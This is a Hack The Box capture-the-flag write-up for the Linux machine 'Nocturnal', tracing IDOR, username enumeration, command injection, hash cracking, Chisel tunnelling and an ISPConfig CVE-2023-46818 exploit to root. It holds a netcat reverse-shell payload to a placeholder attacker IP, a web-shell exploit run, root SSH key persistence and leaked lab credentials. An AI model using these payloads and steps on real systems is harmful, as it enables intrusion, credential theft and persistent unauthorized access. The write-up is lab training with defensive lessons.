![](images/1.png)
# Nocturnal - Hack The Box Write-up

**Platform:** Hack The Box  
**Machine:** Nocturnal  
**Difficulty:** Easy  
**Operating System:** Linux  
**Attack Techniques:** IDOR, Username Enumeration, Credential Discovery, Web Application RCE, SSH Access, Port Forwarding, ISPConfig Exploitation

---

## 1. Overview
![](images/11.png)
Nocturnal is an Easy-rated Linux machine that begins with a web-based file storage application. During enumeration, an IDOR vulnerability allows access to files belonging to other users. One of the exposed documents contains a password that provides access to an administrative account.

The administrator dashboard contains a backup functionality that can be abused to achieve remote command execution. This gives an initial shell as `www-data`.

Further enumeration reveals a SQLite database containing user password hashes. After recovering the password for `tobias`, SSH access to the machine becomes possible.

For the final privilege escalation, an internally accessible ISPConfig application is discovered. By forwarding its port through SSH and exploiting CVE-2023-46818 with administrative credentials, root access can be obtained.

## 2. Reconnaissance

### Port Scanning

I started by scanning all TCP ports to identify the services exposed by the target.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ sudo nmap -sC -sV -p- <TARGET_IP> -oA nmap-scan
```

The scan returned two open ports:

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | HTTP | nginx 1.18.0 Ubuntu |

The HTTP service redirected requests to `nocturnal.htb`.

I added the hostname to the local hosts file:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ echo "<TARGET_IP> nocturnal.htb" | sudo tee -a /etc/hosts
```

### Web Application Inspection

I opened the website in Firefox and also started Burp Suite to intercept and inspect HTTP requests.

The landing page presented a cloud-style file storage application with registration and login functionality.

I created an account and authenticated successfully. The dashboard allowed users to upload files, which looked like a useful feature to investigate.

## 3. Identifying the IDOR Vulnerability

### Testing File Uploads

I created a small text file on the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ echo "test file" > test.txt
```

After attempting to upload it, the application rejected the file because its extension was not supported.

I intercepted the upload request in Burp Suite and changed the filename extension to `.pdf`. The modified request was accepted.

After the upload, the application generated a URL similar to:

```text
http://nocturnal.htb/view.php?username=cn0x&file=test.pdf
```

The `username` parameter caught my attention. Since the application used a username supplied by the client to identify files, I decided to check whether changing this value would expose another user's documents.

### Testing for IDOR

I modified the username parameter from my account to `admin` and resent the request.

Although the response did not immediately reveal a file, it confirmed that the application handled the requested username and returned the available files for that account.

I then decided to enumerate valid usernames using FFUF.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ ffuf -w /usr/share/SecLists/Usernames/xato-net-10-million-usernames.txt -u 'http://nocturnal.htb/view.php?username=FUZZ&file=file.pdf' -fs 2985 -b "PHPSESSID=<SESSION_COOKIE>"
```

The enumeration identified several valid accounts:

```text
admin
amanda
tobias
```

The `amanda` account looked interesting, so I tested it through the file-viewing endpoint.

```text
http://nocturnal.htb/view.php?username=amanda&file=test.pdf
```

The application revealed that Amanda had a file named:

```text
privacy.odt
```

### Extracting Amanda's Document

I downloaded the document using the following URL:

```text
http://nocturnal.htb/view.php?username=amanda&file=privacy.odt
```

Since the file was an OpenDocument text document, I used `odt2txt` to extract its contents.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ odt2txt privacy.odt
```

The document contained a temporary password issued by the IT team:

```text
Dear Amanda,

Nocturnal has set the following temporary password for you:

arHkG7HAI68X8s1J

This password has been set for all our services.
```

This gave me a potentially reusable credential:

```text
Username: amanda
Password: arHkG7HAI68X8s1J
```

I first tested it against SSH, but authentication was unsuccessful.

Instead, I returned to the web application and used the credentials to log in as Amanda.

## 4. Exploiting the Admin Backup Feature

After logging in as Amanda, I noticed an administrative panel accessible from the dashboard.

The panel contained a feature for creating backups. Since it accepted a password parameter and displayed the result of the backup operation, I decided to investigate how the input was processed.

### Testing Command Injection

I entered a simple value:

```text
123
```

I intercepted the backup request using Burp Suite and examined the submitted parameters.

The password field appeared to be passed into the backend process. To test whether the input was vulnerable to command injection, I inserted a newline character followed by a command.

The modified parameter was:

```text
password=123%0Aid
```

Here, `%0A` represents a newline character.

The application executed the additional command and displayed its output, confirming that the backup functionality was vulnerable to command injection.

### Obtaining a Reverse Shell

With command execution confirmed, I prepared a reverse shell using BusyBox Netcat.

First, I started a listener on the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ sudo nc -lvnp 443
```

I then modified the backup request in Burp Suite.

The URL-encoded payload used was:

```text
password=123%0Abusybox%09nc%09<ATTACKER_IP>%09443%09-e%09%2Fbin%2Fbash</dev/null%09&backup=
```

A few details are worth noting:

- `%0A` inserts a newline.
- `%09` represents a tab character.
- The BusyBox Netcat command connects back to the attacker machine.
- `</dev/null` prevents the remaining backup command from interfering with execution.

After sending the request, the listener received a connection.

```text
listening on [any] 443 ...
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 59766
```

I verified the account:

```bash
www-data@nocturnal:~$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The initial foothold was successful, and I now had a shell as `www-data`.

## 5. Privilege Escalation to Tobias

With the initial shell established, I started exploring the application files and the users present on the system.

The home directory contained an account named `tobias`. I also knew that Tobias was one of the valid usernames discovered during the earlier web enumeration.

This suggested that the web application's database might contain useful authentication information.

### Finding the Application Database

After examining the application directories, I located a database file:

```bash
www-data@nocturnal:~/nocturnal_database$ ls
nocturnal_database.db
```

The database was stored in the application's directory. I copied it into the web root so that it could be downloaded from the attacker machine.

```bash
www-data@nocturnal:~/nocturnal_database$ cp nocturnal_database.db ../nocturnal.htb/
```

I then downloaded it through the browser:

```text
http://nocturnal.htb/nocturnal_database.db
```

### Extracting User Password Hashes

On the attacker machine, I checked the downloaded file type.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ file nocturnal_database.db
```

The output identified it as an SQLite database.

I opened it using SQLite:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ sqlite3 nocturnal_database.db
```

Next, I listed the available tables:

```sql
sqlite> .tables
uploads  users
```

The `users` table appeared to contain account information. I queried it:

```sql
sqlite> SELECT * FROM users;
```

The database returned the following records:

```text
1|admin|d725aeba143f575736b07e045d8ceebb
2|amanda|df8b20aa0c935023f99ea58358fb63c4
4|tobias|55c82b1ccd55ab219b3b109b07d5061d
6|kavi|f38cde1654b39fea2bd4f72f1ae4cdda
7|e0Al5|101ad4543a96a7fd84908fd0d802e7db
8|cn0x|62dd5084a03c9358eb1822d33ee94dd3
```

I extracted Tobias's hash:

```text
55c82b1ccd55ab219b3b109b07d5061d
```

I submitted the hash to CrackStation, which successfully recovered the corresponding password:

```text
slowmotionapocalypse
```

### SSH Access as Tobias

I tested the recovered password against SSH:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ ssh tobias@nocturnal.htb
```

Authentication succeeded, and I obtained a shell as Tobias.

```text
tobias@nocturnal:~$
```

I retrieved the user flag:

```bash
tobias@nocturnal:~$ cat user.txt
```

**User flag obtained.**

## 6. Privilege Escalation to Root

Now that I had SSH access as Tobias, I began investigating possible routes to root.

### Checking Sudo Permissions

My first check was to see whether Tobias had any sudo privileges.

```bash
tobias@nocturnal:~$ sudo -l
```

The system returned:

```text
Sorry, user tobias may not run sudo on nocturnal.
```

There were no directly available sudo permissions.

### Identifying Internal Services

I checked the listening TCP and UDP sockets:

```bash
tobias@nocturnal:~$ ss -tuln
```

The output revealed a service listening locally on port `8080`.

Since the service was bound to the local machine, I could not access it directly from the attacker system.

I decided to use Chisel to forward the internal port.

## 7. SSH Pivoting with Chisel

### Transferring Chisel

First, I started a temporary HTTP server on the attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ sudo python3 -m http.server 80
```

From the target machine, I downloaded the Chisel binary:

```bash
tobias@nocturnal:~$ wget http://<ATTACKER_IP>/chisel
```

I made the downloaded binary executable:

```bash
tobias@nocturnal:~$ chmod +x chisel
```

### Starting the Chisel Server

On the attacker machine, I started Chisel in reverse mode:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ ./chisel server -p 8081 --reverse
```

On the target machine, I connected to the server and forwarded the local port 8080.

```bash
tobias@nocturnal:~$ ./chisel client <ATTACKER_IP>:8081 R:8080:127.0.0.1:8080
```

The connection was established successfully.

### Accessing ISPConfig

With the tunnel active, I opened the following address in my browser:

```text
http://127.0.0.1:8080
```

The internal service displayed an ISPConfig login page.

I initially tried Tobias's credentials:

```text
Username: tobias
Password: slowmotionapocalypse
```

That attempt failed.

I then tried the same password with the username `admin`:

```text
Username: admin
Password: slowmotionapocalypse
```

This time, authentication succeeded and I gained access to the ISPConfig administration panel.

## 8. Exploiting ISPConfig - CVE-2023-46818

After identifying the application as ISPConfig, I searched for known vulnerabilities affecting it.

This led me to:

**CVE-2023-46818**

Exploit repository:

https://github.com/ajdumanhug/CVE-2023-46818

The vulnerability affects the handling of the `records` POST parameter in the ISPConfig language-edit functionality. An authenticated administrator can inject PHP code through the vulnerable parameter, potentially resulting in arbitrary command execution.

### Downloading the Exploit

I downloaded the public proof of concept:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ wget https://raw.githubusercontent.com/ajdumanhug/CVE-2023-46818/refs/heads/main/CVE-2023-46818.py
```

### Running the Exploit

The Chisel tunnel was still active, so I targeted the forwarded local service.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ python3 CVE-2023-46818.py http://127.0.0.1:8080 admin slowmotionapocalypse
```

The exploit successfully authenticated and retrieved the required CSRF tokens.

```text
[+] Logging in with username 'admin' and password 'slowmotionapocalypse'
[+] Login successful!
[+] Fetching CSRF tokens...
[+] CSRF ID: language_edit_36cc7ea52d87a07090f76f31
[+] CSRF Key: ae6a2d3694a0ae5044315664fa8b45c0b9139fa0
[+] Injecting shell payload...
[+] Shell written to: http://127.0.0.1:8080/admin/sh.php
[+] Launching shell...
```

The exploit provided an interactive shell through the generated PHP file.

I checked the current identity:

```bash
ispconfig-shell# id
uid=0(root) gid=0(root) groups=0(root)
```

The result confirmed that the vulnerability had provided root-level command execution.

## 9. Establishing Persistent Root SSH Access

To finish with a more convenient shell, I generated an SSH key pair on the attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ ssh-keygen -t rsa
```

I saved the private key as `persist` and the public key as `persist.pub`.

Next, I appended the public key to root's authorized keys file from the ISPConfig shell.

```bash
ispconfig-shell# echo "<YOUR_PUBLIC_KEY>" >> /root/.ssh/authorized_keys
```

I could now authenticate directly as root using the generated private key:

```bash
iamwhoiam@stp369:~/HTB/Nocturnal$ ssh -i persist root@nocturnal.htb
```

The SSH login succeeded.

Finally, I retrieved the root flag:

```bash
root@nocturnal:~# cat root.txt
```

**Root flag obtained.**

---
![](images/2.png)

## 10. Attack Chain Summary

1. Scanned the target and identified SSH and HTTP services.
2. Enumerated the file-storage application and discovered an IDOR vulnerability.
3. Enumerated usernames and accessed Amanda's document.
4. Recovered Amanda's temporary password and authenticated to the web application.
5. Abused the backup functionality to achieve command injection.
6. Obtained a reverse shell as `www-data`.
7. Retrieved the SQLite database and extracted Tobias's password hash.
8. Cracked the hash and authenticated over SSH as `tobias`.
9. Discovered the internal ISPConfig service on port 8080.
10. Used Chisel to forward the internal service to the attacker machine.
11. Authenticated to ISPConfig using the recovered administrator credentials.
12. Exploited CVE-2023-46818 to obtain root-level command execution.
13. Added an SSH public key and established root SSH access.

## 11. Key Security Lessons

- **IDOR vulnerabilities:** Applications should enforce server-side authorization checks before returning user-specific files.
- **Username enumeration:** Responses should avoid revealing whether a particular account exists.
- **Credential management:** Temporary passwords should not be reused across multiple services.
- **Command injection:** User-controlled input must never be passed unsafely into operating-system commands.
- **Database protection:** Application databases should not be exposed through the web root.
- **Password hashing:** Password hashes should use modern password-hashing algorithms with appropriate salts and work factors.
- **Internal service exposure:** Administrative interfaces should be protected and should not rely solely on being bound to localhost.
- **ISPConfig updates:** Vulnerable application versions should be patched, and administrative access should be restricted.
- **SSH key security:** Root SSH access should be carefully controlled, and unauthorized changes to `authorized_keys` should be monitored.

**Disclaimer:** This write-up documents exploitation techniques performed in an authorized Hack The Box lab environment. Do not test these techniques against systems without explicit permission.
